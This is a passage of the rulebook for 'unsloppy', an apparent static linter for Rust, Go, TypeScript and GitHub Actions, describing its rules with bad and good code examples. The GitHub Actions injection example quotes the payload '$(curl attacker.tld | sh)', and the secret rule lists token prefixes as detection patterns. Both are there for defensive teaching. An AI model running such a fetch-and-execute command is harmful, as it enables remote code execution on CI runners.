# `unsloppy` Rulebook: D0 Static Rules, Companions, Custom Rules & Waivers

`unsloppy check` executes **98 deterministic `D0` static rules** across `CORE_*` (11), `RUST_*` (54), `GO_*` (18), `TS_*` (11), and `WIRE_*` (4) in under 500 ms without invoking a compiler or an LLM. When installed in your workspace, it also ingests structured findings from `deslop-please` (`v0.3.0+`), `cargo-deslopfy` (`v0.5.0+`), `anti-slop` (`v4.1+`), `tokensave`, and Rust ecosystem/deep tools (`cargo-audit`, `cargo-vet`, `cargo-hakari`, `cargo-geiger`, `cargo-anneal`, `cargo-llvm-cov`, `cargo-mutants`, `cargo-careful`, `rust-anything`, `fast-anything`).

Every finding reports **What failed**, **Why it matters**, and **Exact Fix instructions**, and can be inspected interactively from the CLI or MCP:

```bash
unsloppy rules                         # list all 98 native D0 rules
unsloppy rules --lang rust             # filter by rust, go, typescript (ts), wire, or agnostic
unsloppy rules --query timeout         # search IDs, summaries, rationales, and fixes
unsloppy rules show RUST_PROD_UNWRAP   # print full summary, why, and fix for one rule
```

---

## Table of Contents

1. [Architecture & Detection Semantics](#1-architecture--detection-semantics)
2. [All 98 Native D0 Rules](#2-all-98-native-d0-rules)
   - [2.1 `CORE_*` — Language-Agnostic & GitHub Actions Rules (11)](#21-core_--language-agnostic--github-actions-rules-11)
   - [2.2 `RUST_*` — Rust, Cargo, BeautifulRust & API Guidelines Rules (54)](#22-rust_--rust-cargo-beautifulrust--api-guidelines-rules-54)
     - [2.2.1 Panic & Crash Safety (4)](#221-panic--crash-safety-4)
     - [2.2.2 Async & Concurrency (4)](#222-async--concurrency-4)
     - [2.2.3 Security, I/O & Resource Bounds (7)](#223-security-io--resource-bounds-7)
     - [2.2.4 Unsafe & Soundness (6)](#224-unsafe--soundness-6)
     - [2.2.5 BeautifulRust & Rust API Guidelines R1–R50 (14)](#225-beautifulrust--rust-api-guidelines-r1r50-14)
     - [2.2.6 Error Handling & Lint Hygiene (9)](#226-error-handling--lint-hygiene-9)
     - [2.2.7 Architecture, Cargo Manifests & Test Hygiene (10)](#227-architecture-cargo-manifests--test-hygiene-10)
   - [2.3 `GO_*` — Go Safety, Concurrency, UI & Architecture Rules (18)](#23-go_--go-safety-concurrency-ui--architecture-rules-18)
     - [2.3.1 Error & Panic Safety (5)](#231-error--panic-safety-5)
     - [2.3.2 Concurrency, Timers & Reactive UI Thread Safety (6)](#232-concurrency-timers--reactive-ui-thread-safety-6)
     - [2.3.3 HTTP, SQL & Subprocess Safety (6)](#233-http-sql--subprocess-safety-6)
     - [2.3.4 Package Architecture (1)](#234-package-architecture-1)
   - [2.4 `TS_*` — TypeScript Safety, Async & Architecture Rules (11)](#24-ts_--typescript-safety-async--architecture-rules-11)
     - [2.4.1 Type Safety, Suppressions & Secrets (4)](#241-type-safety-suppressions--secrets-4)
     - [2.4.2 Async, Error Handling & Runtime Pitfalls (6)](#242-async-error-handling--runtime-pitfalls-6)
     - [2.4.3 Module Layer Architecture (1)](#243-module-layer-architecture-1)
   - [2.5 `WIRE_*` — Cross-Language Backend/Frontend Contract Rules (4)](#25-wire_--cross-language-backendfrontend-contract-rules-4)
3. [Complete Companion Rule Reference](#3-complete-companion-rule-reference)
   - [3.1 `DESLOP_PLEASE_*` (`deslop-please` v0.3.0+)](#31-deslop_please_-deslop-please-v030)
   - [3.2 `DESLOPFY_*` (`cargo-deslopfy` v0.5.0+)](#32-deslopfy_-cargo-deslopfy-v050)
   - [3.3 `ANTISLOP_*` (`anti-slop` v4.1+)](#33-antislop_-anti-slop-v41)
   - [3.4 `TOKENSAVE_*` (`tokensave`)](#34-tokensave_-tokensave)
   - [3.5 Rust Ecosystem & Deep Companions (`CARGO_*`, `RUST_ANYTHING_*`, `FAST_ANYTHING_*`)](#35-rust-ecosystem--deep-companions-cargo_-rust_anything_-fast_anything_)
4. [Custom Rules Cookbook (`[[custom_rules]]`)](#4-custom-rules-cookbook-custom_rules)
5. [Disabling Rules, Inline Suppressions & Human-Only Waivers](#5-disabling-rules-inline-suppressions--human-only-waivers)

---

## 1. Architecture & Detection Semantics

### 1.1 AST Parsing vs. Automatic Lexical Fallback

Every language pack parses source files into a real AST first for structural precision, and falls back seamlessly to a comment/string-stripped lexical scanner if a file contains mid-edit syntax errors:

- **Rust (`pack-rust`, `syn` + `proc-macro2` `span-locations`)**:
  - Parses each `.rs` file once via `syn::parse_file` with `span-locations` enabled so every AST node maps back to exact 1-based line numbers.
  - Drives AST-level region stripping (`#[cfg(test)]`, `impl Drop`), multi-line function signature checks (`RUST_RAW_BOOL_PARAM`, `RUST_BORROWED_OWNED_PARAM`, `RUST_PUB_REF_OWNED_PARAM`, `RUST_BOX_DYN_ERROR_API`, `RUST_PUBLIC_WEAK_ERROR`, `RUST_PUBLIC_STRING_ERROR`, `RUST_RC_IN_PUBLIC_API`, `RUST_BOX_DYN_ANY`, `RUST_PUBLIC_GET_PREFIX`, `RUST_BUILDER_WITH_PREFIX`, `RUST_PUBLIC_RESULT_NO_ERRORS_DOC`, `RUST_UNSAFE_FN_NO_SAFETY_DOC`), async/lock analysis (`RUST_MUTEX_ACROSS_AWAIT`, `RUST_BLOCKING_IN_ASYNC`), call-graph regex caching (`RUST_UNCACHED_REGEX`), UTF-8 byte-slice bounds checks (`RUST_UTF8_BYTE_SLICE`), and BeautifulRust checks (`RUST_STATIC_MUT`, `RUST_CHECK_THEN_UNWRAP`, `RUST_LOSSY_MAP_ERR`, `RUST_PROCESS_EXIT_IN_LIB`, `RUST_CATCH_UNWIND_IN_LIB`, `RUST_SILENT_RESULT_OK`).
  - **Bounded Container-Macro Descent (`crates/pack-rust/src/ast/macro_descent.rs`)**: AST visitors (`RegionVisitor`, `SignatureVisitor`, `AsyncRulesVisitor`) descend into container macros (`cfg_if!`, `select!`, `join!`, and brace/statement/expression macro bodies) up to `MAX_MACRO_DEPTH = 4` while preserving original source spans. Template bodies of `macro_rules!` definitions (`is_macro_definition`) are explicitly skipped so macro definitions do not trigger false positives.
- **Go (`pack-go`, `tree-sitter-go`)**:
  - Parses `.go` files via `tree-sitter-go` (`crates/pack-go/src/ast.rs`). Tracks package kind (`package main` vs. library packages), `http.Handler` parameter signatures (`http.ResponseWriter`, `*http.Request`), `for`-loop and closure nesting (`GO_DEFER_IN_LOOP`, `GO_TIME_AFTER_IN_LOOP`), `StdoutPipe`/`StderrPipe` vs. `Start`/`Output`/`CombinedOutput` state (`GO_UNREAD_CMD_PIPE`), `time.NewTicker` `.Stop()` tracking (`GO_TICKER_NO_STOP`), goroutine UI signal mutations outside `ui.PostUI` (`GO_BG_UI_MUTATION`), and signal writes inside `ui.Node` render functions (`GO_VIEW_RENDER_SIGNAL_WRITE`).
  - **Architecture lints**: Evaluates root and nested `.go-arch-lint.yml` (v3) `components`, `deps`, and `vendor` rules (`GO_ARCH_BOUNDARY`).
- **TypeScript / JavaScript (`pack-ts`, `oxc_parser`)**:
  - Parses `.ts`/`.tsx` files via `oxc_parser` backed by thread-local `oxc_allocator::Allocator` arenas (`with_ts_allocator`) reused across Rayon worker threads (`crates/pack-ts/src/ast.rs`). Checks explicit `any`, double-cast type laundering (`as unknown as T` / `as any as T`) without `// SAFETY:`, empty `catch` blocks without explanatory comments, `async` functions lacking `await`, `void` promises lacking `.catch(...)`, and `ts_layer_order` upward imports (`TS_ARCH_BOUNDARY`).
- **Automatic Lexical Fallback**:
  - When `syn::parse_file` fails, `tree-sitter-go` reports `root.has_error()`, or `oxc_parser` reports `ret.panicked || !ret.errors.is_empty()`, the pack transparently switches to its comment/string-stripped line scanner (`strip.rs` + lexical predicates). Incomplete mid-edit files never crash `unsloppy check`.

### 1.2 File Discovery, Directory Exclusions & Test-Region Exclusion

File discovery (`crates/core-scanner/src/walker.rs`) walks the workspace in parallel via `ignore::WalkBuilder`, skipping symlinks, `.gitignore`/`.git/info/exclude` entries, and default build/state directories (`.git`, `target`, `node_modules`, `dist`, `build`, `vendor`, `.unsloppy`, `.deslop`, `.ohmyrust`, `.tokensave`), plus any `exclude_dirs` configured in `unsloppy.toml` / `deslop.toml`. Source reads are bounded (`16 MiB` for language files, `2 MiB` for agnostic configs).

Each file is classified into a `FileScope` (`classify_scope`):

| Scope | Path / Filename Patterns | Behavior |
|---|---|---|
| `Test` | Path segments `tests`, `test`, `__tests__`, `testdata`; files named `tests.rs`, `*_test.rs`, `*_tests.rs`, `*_test.go`, `*.test.{ts,tsx,js,mjs}`, `*.spec.{ts,tsx,js,mjs}` | Excluded from production-only rules (`RUST_PROD_UNWRAP`, `CORE_CRYPTIC_ERROR_COPY`, `CORE_HARDCODED_SECRET`, etc.); still checked by test-hygiene rules (`RUST_UNJUSTIFIED_IGNORE_TEST`). |
| `Bench` | Path segments `benches`, `bench`, or `*_bench.rs` | Excluded from `FileScope::Production` rules unless `is_production_code()` applies. |
| `Example` | Path segments `examples`, `example` | Excluded from `FileScope::Production` rules. |
| `BuildScript` | `build.rs` outside `src/` | Treated as build-time tooling (`is_production_code()` is true for non-test/bench/example code; `CORE_LARGE_FILE` and `CORE_CRYPTIC_ERROR_COPY` check `FileScope::Production`). |
| `Production` | All remaining source files and manifests | Subject to all active D0 rules. |

**In-file Rust test-region exclusion (`crates/pack-rust/src/ast/regions.rs`)**:
- AST `RegionVisitor` marks every line inside `#[test]`, `#[*::test]` (such as `#[tokio::test]`), `#[cfg(test)]`, `#[cfg(all(test, ...))]`, and `#[cfg(any(..., test))]` as `in_test = true`, while explicitly **keeping `#[cfg(not(test))]` as production code**.
- Out-of-line test modules (`#[cfg(test)] mod foo;` resolved via `collect_cfg_test_module_paths`) are also marked as test files.
- Inside `cfg_if!` blocks, outer branch `#[cfg(...)]` attributes are propagated onto each contained item before `has_test_attr` runs.
- In lexical fallback mode, `strip.rs` and `core-scanner/src/rules/mod.rs` track `#[cfg(test)]` / `#[cfg(all(test` brace depth to skip test blocks.

### 1.3 `impl Drop` Detection

In `crates/pack-rust/src/ast/regions.rs`, `RegionVisitor::visit_item_impl` inspects every trait `impl` block whose trait path ends in `Drop` (`impl Drop for T` or `impl std::ops::Drop for T`) and marks its entire span as `in_drop_impl = true` (with a lexical fallback in `strip.rs` when AST parsing fails). Lines with `in_drop_impl == true` and `in_test == false` trigger `RUST_DROP_PANIC` (instead of `RUST_PROD_UNWRAP` / `RUST_PROD_PANIC`) whenever `.unwrap()`, `.expect()`, or `panic!`/`unimplemented!`/`unreachable!` appears.

### 1.4 Priority Tiers (`P0`–`P3`), Certainty Levels & False-Positive Heuristics (`~`)

`unsloppy` enriches every finding with deterministic triage metadata (`crates/core-receipt/src/batch_hints.rs` and `crates/core-receipt/src/organize/classify.rs`):

- **Priority Tiers (`P0`–`P3`, `finding_priority`)**:
  - **`P0` (Highest urgency)**: Security, unsafety, injection, secrets, expired waivers, or `RuntimeD2` findings — any rule ID starting with `SEC_` or containing `UNSAFE`, `INJECTION`, `SECRET`, `EXPIRED_WAIVER`, or `layer == Layer::RuntimeD2`.
  - **`P1`**: Blocking `Severity::Error` findings not already in `P0`.
  - **`P2`**: Architectural and maintainability `Severity::Warning` findings (rule IDs containing `TOO_LONG`, `LONG_FILE`, `CYCLE`, `TANGLE`, `FIELD_LEAK`, `WIDE_DIRECTORY`, `SHALLOW`, `TIME_IN_TEST`, `LAYER`, `CLONE`, `DEAD`, or `DUP`).
  - **`P3`**: Hygiene and cleanup `Severity::Warning` findings.
- **Certainty Levels (`high` / `medium` / `low`)**:
  - **`high`**: Any `Severity::Error` finding, or rule IDs starting with `SEC_` or containing `UNSAFE`, `UNWRAP`, or `EXPIRED_WAIVER`.
  - **`medium`**: `Severity::Warning` findings from native rules or companion tools outside the low-confidence heuristics below.
  - **`low` (flagged as `possible_false_positive = true`, rendered with `~` in human output)**:
    1. Findings whose message contains `[unmatched rename/move]` (diff rename artifact).
    2. `FAN_IN` warnings on shared core/utility paths (`core-`, `/util`, `/common`, `/shared`, `config.rs`, `exec.rs`, `fs.rs`, `types.rs`).
    3. `Severity::Warning` findings inside non-production paths (`/tests/`, `tests/`, `/fixtures/`, `/testdata/`, `/examples/`, `/mocks/`, `.gen.`, `_generated`, `*_test.rs`, `*_test.go`, `*.test.ts`, `*.spec.ts`) — **except** `*TIME_IN_TEST`, which specifically targets tests.

---

## 2. All 98 Native D0 Rules

> **Note on configuration & state filenames**: `unsloppy` reads `unsloppy.toml` (falling back to legacy `deslop.toml`) and `.unsloppy/waivers.json` (falling back to legacy `.deslop/waivers.json`). Rule summaries, rationales, and fixes below match the canonical rule catalog verbatim.

---

### 2.1 `CORE_*` — Language-Agnostic & GitHub Actions Rules (11)

Enforced across all scannable source files, manifests, waivers, workspace crate DAGs, and `.github/workflows/*.{yml,yaml}`:

#### `CORE_HARDCODED_SECRET`
- **Severity:** `error` · **Language:** `agnostic` · **Layer:** `D0-static`
- **Summary:** Hardcoded API token or private key literal found in non-test code.
- **Why it matters:** Committed credentials leak to anyone with repository access and force emergency key rotation.
- **How to fix:** Read the secret from an environment variable or encrypted secret store instead of embedding it in source code.

#### `CORE_LARGE_FILE`
- **Severity:** `warning` · **Language:** `agnostic` · **Layer:** `D0-static`
- **Summary:** Production source file exceeds `max_prod_file_lines` in `deslop.toml` (default: 800 lines).
- **Why it matters:** Monolithic files accumulate unrelated responsibilities, slow reviews, and obscure bugs.
- **How to fix:** Split cohesive responsibilities into smaller focused modules under the same domain directory.

#### `CORE_TRIVIAL_WAIVER`
- **Severity:** `error` · **Language:** `agnostic` · **Layer:** `D0-static`
- **Summary:** Inline or project waiver lacks a concrete technical justification.
- **Why it matters:** Placeholder reasons like 'fix' or 'todo' turn waivers into silent rule bypasses without accountability.
- **How to fix:** Write a concrete explanation (>= 12 chars) naming the invariant or external constraint that makes this exception safe.

#### `CORE_NON_ATOMIC_SECRET_WRITE`
- **Severity:** `error` · **Language:** `agnostic` · **Layer:** `D0-static`
- **Summary:** Direct non-atomic write to a credential, token, or config file.
- **Why it matters:** A crash or power loss mid-write leaves a truncated or corrupted secret/config file on disk.
- **How to fix:** Write to a sibling temporary file in the same directory, flush/fsync to disk, and atomically rename into place.

#### `CORE_CRYPTIC_ERROR_COPY`
- **Severity:** `warning` · **Language:** `agnostic` · **Layer:** `D0-static`
- **Summary:** Error constructor emits a bare or vague message such as "error" or "failed".
- **Why it matters:** Vague error messages force operators and users to read source code to learn what failed or how to recover.
- **How to fix:** Rewrite the error message to state what failed, the relevant path/value, and what action fixes it.

#### `CORE_BOUNDARY_DAG`
- **Severity:** `error` · **Language:** `agnostic` · **Layer:** `D0-static`
- **Summary:** Workspace crate dependency violates layer ordering or introduces a dependency cycle.
- **Why it matters:** Upward or cyclic crate edges break modular architecture and cause unnecessary rebuild cascades.
- **How to fix:** Move shared contracts into a lower-layer crate matching `layer_order` in `deslop.toml` so dependencies only point downward without cycles.

#### `CORE_EXPIRED_WAIVER`
- **Severity:** `error` · **Language:** `agnostic` · **Layer:** `D0-static`
- **Summary:** Project waiver has passed its `expires_on` deadline.
- **Why it matters:** Expired exceptions allow temporary debt to silently stay permanently unfixed.
- **How to fix:** Resolve the underlying finding and delete the waiver entry from `.deslop/waivers.json`.

#### `CORE_STALE_WAIVER`
- **Severity:** `warning` · **Language:** `agnostic` · **Layer:** `D0-static`
- **Summary:** Project waiver matches zero findings or references a missing file.
- **Why it matters:** Dead waiver entries clutter verification receipts and risk masking future bugs at the same file path.
- **How to fix:** Remove unused entries from `.deslop/waivers.json`.

#### `CORE_GHA_TEMPLATE_INJECTION`
- **Severity:** `error` · **Language:** `agnostic` · **Layer:** `D0-static`
- **Summary:** GitHub Actions `run:` script directly interpolates untrusted `${{ github.event.* }}` input.
- **Why it matters:** Untrusted PR/issue titles, bodies, branch names, and comments execute arbitrary shell commands in CI runners.
- **How to fix:** Bind `${{ ... }}` to a step `env:` variable and reference it via quoted `"$VAR"` inside `run:`.

#### `CORE_GHA_UNSAFE_TRIGGER_OR_PERMS`
- **Severity:** `warning` · **Language:** `agnostic` · **Layer:** `D0-static`
- **Summary:** GitHub Actions workflow uses `permissions: write-all` or checks out untrusted PR head under `pull_request_target`.
- **Why it matters:** Excessive `GITHUB_TOKEN` permissions or running untrusted fork code in `pull_request_target` leaks repository write tokens and secrets.
- **How to fix:** Declare minimal `permissions` (`contents: read`) and avoid checking out `github.event.pull_request.head.*` under `pull_request_target`.

#### `CORE_GHA_TAR_MACOS_METADATA`
- **Severity:** `warning` · **Language:** `agnostic` · **Layer:** `D0-static`
- **Summary:** GitHub Actions workflow creates a `tar` archive without `COPYFILE_DISABLE=1` or `--no-mac-metadata`.
- **Why it matters:** On macOS runners, BSD `tar` embeds `._*` AppleDouble resource-fork files that pollute extracted archives and fail GNU/cross-platform checks.
- **How to fix:** Prefix the command with `COPYFILE_DISABLE=1 tar ...` or pass `--no-mac-metadata` (or set `COPYFILE_DISABLE: "1"` in step `env:`).

#### Examples (`CORE_*`)

**`CORE_HARDCODED_SECRET`** — Never commit literals matching token prefixes (`AKIA`, `ghp_`, `github_pat_`, `sk-proj-`, `sk-ant-`, `xoxb-`, `xoxp-`) or PEM private keys:

```rust
// Bad: literal token committed to source
const GITHUB_TOKEN: &str = "ghp_redacted";

// Good: load credentials from environment or secret manager at runtime
fn github_token() -> Result<String, ConfigError> {
    std::env::var("GITHUB_TOKEN").map_err(|_| ConfigError::MissingEnv("GITHUB_TOKEN"))
}
```

**`CORE_NON_ATOMIC_SECRET_WRITE`** — Never truncate-write secrets or `waivers.json` directly:

```rust
// Bad: crash mid-write leaves truncated credential file
std::fs::write("token.json", payload)?;

// Good: write to sibling temp file, fsync, and atomically rename
core_io::atomic_write(Path::new("token.json"), payload.as_bytes())?;
```

**`CORE_GHA_TEMPLATE_INJECTION`** — Never interpolate `${{ github.event.* }}` directly inside `run:`:

```yaml
# Bad: PR title like `$(curl attacker.tld | sh)` executes in the runner shell
- name: Greet PR
  run: echo "Title: ${{ github.event.pull_request.title }}"

# Good: bind untrusted expressions to `env:` and double-quote "$VAR"
- name: Greet PR
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: printf 'Title: %s\n' "$PR_TITLE"
```

**`CORE_BOUNDARY_DAG`** — Dependencies in `unsloppy.toml` / `deslop.toml` (`layer_order` / `crate_order`) must point strictly downward:

```toml
# unsloppy.toml
layer_order = ["core", "pack", "mcp", "cli"]

# Bad: crates/core-scanner/Cargo.toml depends on `pack-rust` (upward edge: pack > core)
# Good: move shared types into `core-contract` so `pack-rust` and `core-scanner` both depend downward
```

---

### 2.2 `RUST_*` — Rust, Cargo, BeautifulRust & API Guidelines Rules (54)

#### 2.2.1 Panic & Crash Safety (4)

##### `RUST_PROD_UNWRAP`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Production code calls `.unwrap()` or `.expect()`, which panics and crashes on Err/None.
- **Why it matters:** AI-generated unwraps turn recoverable runtime conditions into immediate process crashes.
- **How to fix:** Propagate errors with `?`, use pattern matching (`let ... else`), or handle the fallback explicitly.

##### `RUST_PROD_PANIC`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Production code invokes `panic!`, `unimplemented!`, or `unreachable!`.
- **Why it matters:** Explicit panic macros in production binaries or libraries abort callers without recovery.
- **How to fix:** Return a descriptive `Result::Err` or handle all enum variants safely without panicking.

##### `RUST_DROP_PANIC`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `impl Drop` contains a panicking call (`.unwrap()`, `.expect()`, or `panic!`).
- **Why it matters:** Panicking inside Drop while unwinding another panic immediately aborts the entire process.
- **How to fix:** Log cleanup errors, ignore non-critical ones explicitly with a comment, or expose an explicit `close() -> Result<...>` method.

##### `RUST_DBG_OR_TODO`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Leftover `dbg!` or `todo!` macro found in production code.
- **Why it matters:** `dbg!` leaks internal state to stderr and `todo!` crashes at runtime if reached.
- **How to fix:** Remove `dbg!` debug statements and replace `todo!` with the finished implementation or `Result::Err`.

###### Examples (Panic & Crash Safety)

**`RUST_PROD_UNWRAP`** — Propagate or handle `Option`/`Result` instead of panicking:

```rust
// Bad: crashes process if header or env var is absent
fn parse_limit(raw: Option<&str>) -> usize {
    raw.unwrap().parse().expect("valid integer")
}

// Good: explicit contextual error propagation
fn parse_limit(raw: Option<&str>) -> Result<usize, LimitError> {
    let text = raw.ok_or(LimitError::Missing)?;
    text.parse::<usize>().map_err(|source| LimitError::Invalid {
        input: text.to_string(),
        source,
    })
}
```

**`RUST_DROP_PANIC`** — Never panic during `Drop` unwinding:

```rust
// Bad: double-panic aborts immediately if `flush()` fails during stack unwind
impl Drop for FileSink {
    fn drop(&mut self) {
        self.writer.flush().unwrap();
    }
}

// Good: report cleanup failure without panicking, and offer fallible `close()`
impl Drop for FileSink {
    fn drop(&mut self) {
        if let Err(err) = self.writer.flush() {
            tracing::warn!(error = %err, "failed to flush FileSink during drop");
        }
    }
}
```

---

#### 2.2.2 Async & Concurrency (4)

##### `RUST_MUTEX_ACROSS_AWAIT`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `std::sync::Mutex` or `RwLock` used inside an `async fn` containing `.await`.
- **Why it matters:** Holding a synchronous OS lock across `.await` can deadlock the async executor thread.
- **How to fix:** Drop the guard inside a tight `{ ... }` block before `.await`, read an immutable snapshot (read-copy-update / `Arc::clone`), or use an async-aware lock.

##### `RUST_BLOCKING_IN_ASYNC`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Synchronous blocking call (`std::thread::sleep` or `std::fs::`) inside an `async fn`.
- **Why it matters:** Blocking OS threads inside async tasks stalls unrelated concurrent tasks and triggers latency spikes.
- **How to fix:** Use async timer/filesystem APIs or offload blocking work via `spawn_blocking`.

##### `RUST_UNBOUNDED_CHANNEL`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Unbounded multi-producer, single-consumer (MPSC) channel created without backpressure limits.
- **Why it matters:** Fast producers or stalled consumers grow unbounded queues until the process runs out of memory.
- **How to fix:** Use a bounded channel (`std::sync::mpsc::sync_channel(cap)` or `tokio::sync::mpsc::channel(cap)`) matching your backpressure budget.

##### `RUST_POISON_INTO_INNER`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Recovers a poisoned `Mutex`/`RwLock` via `.into_inner()`, masking an earlier panic.
- **Why it matters:** Lock poisoning signals that a thread panicked mid-mutation, leaving protected data in a potentially torn or invariant-breaking state.
- **How to fix:** Propagate the lock error or reconstruct clean state instead of blindly unwrapping poisoned guards with `.into_inner()`.

###### Examples (Async & Concurrency)

**`RUST_MUTEX_ACROSS_AWAIT`** — Scope `std::sync::MutexGuard` strictly before any `.await`:

```rust
// Bad: OS mutex guard stays alive across `.await`, risking executor deadlock
async fn update_cache(state: &std::sync::Mutex<Vec<String>>, url: &str) -> Result<(), Error> {
    let mut guard = state.lock().map_err(|_| Error::Poisoned)?;
    let body = fetch_text(url).await?;
    guard.push(body);
    Ok(())
}

// Good: perform `.await` outside the lock, then take a short synchronous lock
async fn update_cache(state: &std::sync::Mutex<Vec<String>>, url: &str) -> Result<(), Error> {
    let body = fetch_text(url).await?;
    let mut guard = state.lock().map_err(|_| Error::Poisoned)?;
    guard.push(body);
    Ok(())
}
```

**`RUST_BLOCKING_IN_ASYNC`** — Offload blocking I/O or use async primitives (`spawn_blocking` closures are recognized by the AST visitor and do not false-positive):

```rust
// Bad: blocks the Tokio worker thread on synchronous disk I/O
async fn load_cfg(path: &Path) -> std::io::Result<String> {
    std::fs::read_to_string(path)
}

// Good: use tokio::fs or spawn_blocking
async fn load_cfg(path: PathBuf) -> std::io::Result<String> {
    tokio::task::spawn_blocking(move || std::fs::read_to_string(path))
        .await
        .map_err(std::io::Error::other)?
}
```

---

#### 2.2.3 Security, I/O & Resource Bounds (7)

##### `RUST_UNREAD_PIPED_STDIO`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Spawns a child process with `Stdio::piped()` without draining its pipes or calling `wait_with_output`.
- **Why it matters:** Once a child writes more than ~64 KiB into an unread OS pipe, the child deadlocks forever while waiting.
- **How to fix:** Call `.wait_with_output()`, drain `.stdout.take()` / `.stderr.take()`, or route stdio to `Stdio::null()`/`inherit()`.

##### `RUST_UNBOUNDED_DEFLATE`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `DeflateDecoder::new(...).read_to_end(...)` reads compressed data without a `.take(limit)` cap.
- **Why it matters:** A tiny crafted compressed payload (ZIP bomb) expands to gigabytes and crashes the process by exhausting memory (OOM).
- **How to fix:** Wrap the decoder in `.take(MAX_BYTES)` before calling `read_to_end` or `read_to_string`.

##### `RUST_SQLITE_DEFERRED_TX`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** SQLite write transaction uses default `DEFERRED` mode instead of `IMMEDIATE`.
- **Why it matters:** Under SQLite write-ahead logging (WAL) contention, upgrading a DEFERRED read lock to write fails immediately with SQLITE_BUSY and ignores `busy_timeout`.
- **How to fix:** Start write transactions with `BEGIN IMMEDIATE` (for example `conn.transaction_with_behavior(TransactionBehavior::Immediate)`).

##### `RUST_UNCACHED_REGEX`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `Regex::new(...)` compiles a regular expression outside `OnceLock`/`LazyLock`.
- **Why it matters:** Recompiling regexes inside loops or functions wastes CPU on every invocation.
- **How to fix:** Cache compiled regexes once using `static RE: OnceLock<Regex>` or `LazyLock<Regex>`, or use plain prefix/substring checks.

##### `RUST_UTF8_BYTE_SLICE`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Indexes a `str` or `String` with a non-zero byte range without checking UTF-8 char boundaries.
- **Why it matters:** Byte-slicing `&s[..n]` or `&s[a..b]` panics at runtime whenever index falls inside a multi-byte UTF-8 character or exceeds length.
- **How to fix:** Use `.get(..n)`, `.chars().take(n)`, or guard the slice explicitly with `.is_char_boundary(...)` or `.is_ascii()`.

##### `RUST_HTTP_CLIENT_NO_TIMEOUT`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Constructs `reqwest::Client::new()` or calls `reqwest::get(...)` without explicit timeouts.
- **Why it matters:** Default `reqwest::Client::new()` has no request timeout, letting stalled sockets or hanging upstreams tie up worker tasks indefinitely.
- **How to fix:** Build the client via `reqwest::Client::builder().connect_timeout(...).timeout(...).build()`.

##### `RUST_UNBOUNDED_BODY_TO_BYTES`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Buffers an HTTP body using `to_bytes(..., usize::MAX)` without a byte limit.
- **Why it matters:** Passing `usize::MAX` lets a single malicious or runaway upstream/client payload exhaust process memory (OOM).
- **How to fix:** Pass a bounded `MAX_*_BODY_BYTES` constant (e.g. `16 * 1024 * 1024`) to `to_bytes` instead of `usize::MAX`.

###### Examples (Security, I/O & Resource Bounds)

**`RUST_UNREAD_PIPED_STDIO`** — Always drain child pipes or use `wait_with_output()`:

```rust
// Bad: child deadlocks once stdout/stderr exceeds the ~64 KiB OS pipe buffer
let mut child = Command::new("git").arg("diff").stdout(Stdio::piped()).spawn()?;
let status = child.wait()?;

// Good: wait_with_output() drains stdout and stderr concurrently until EOF
let output = Command::new("git").arg("diff").output()?;
```

**`RUST_SQLITE_DEFERRED_TX`** — Acquire the SQLite write lock up front so `busy_timeout` works under WAL contention:

```rust
// Bad: conn.transaction() defaults to DEFERRED; upgrade to write fails immediately with SQLITE_BUSY
let tx = conn.transaction()?;

// Good: acquire write intent immediately so SQLite honors busy_timeout
let tx = conn.transaction_with_behavior(TransactionBehavior::Immediate)?;
```

**`RUST_UNBOUNDED_DEFLATE`** — Cap decompression against ZIP bombs:

```rust
// Bad: tiny compressed payload can expand to gigabytes in memory
let mut out = Vec::new();
DeflateDecoder::new(bytes).read_to_end(&mut out)?;

// Good: enforce an explicit decompressed byte ceiling
const MAX_INFLATE_BYTES: u64 = 16 * 1024 * 1024;
let mut out = Vec::new();
DeflateDecoder::new(bytes).take(MAX_INFLATE_BYTES).read_to_end(&mut out)?;
```

---

#### 2.2.4 Unsafe & Soundness (6)

##### `RUST_UNDOCUMENTED_UNSAFE`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `unsafe` block or item lacks an adjacent `// SAFETY:` invariant comment.
- **Why it matters:** Unjustified `unsafe` blocks make memory-safety audits impossible and hide undefined behavior assumptions.
- **How to fix:** Eliminate `unsafe` if safe Rust works, or document the exact safety invariant in a `// SAFETY: ...` comment right above.

##### `RUST_WEAK_SAFETY_COMMENT`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** `// SAFETY:` comment is too short or uses placeholder words instead of a real invariant.
- **Why it matters:** Placeholder comments like `// SAFETY: ok` explain nothing about aliasing, lifetimes, or bounds.
- **How to fix:** State the concrete invariant upheld by callers or prior checks (at least 12 characters).

##### `RUST_TRANSMUTE`
- **Severity:** `error` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Production code uses `mem::transmute` for unchecked type reinterpretation.
- **Why it matters:** `transmute` bypasses type, alignment, and validity guarantees and easily triggers undefined behavior.
- **How to fix:** Use safe conversions (`from_le_bytes`, `bytemuck`, explicit `From`/`TryFrom`, or safe destructuring).

##### `RUST_MEM_FORGET`
- **Severity:** `warning` · **Language:** `rust` · **Layer:** `D0-static`
- **Summary:** Production code calls `mem::forget(...)`, bypassing `Drop` destructors.
- **Why it matters:** Forgetting owned values silently leaks file descriptors, locks, and RAII cleanup invariants.
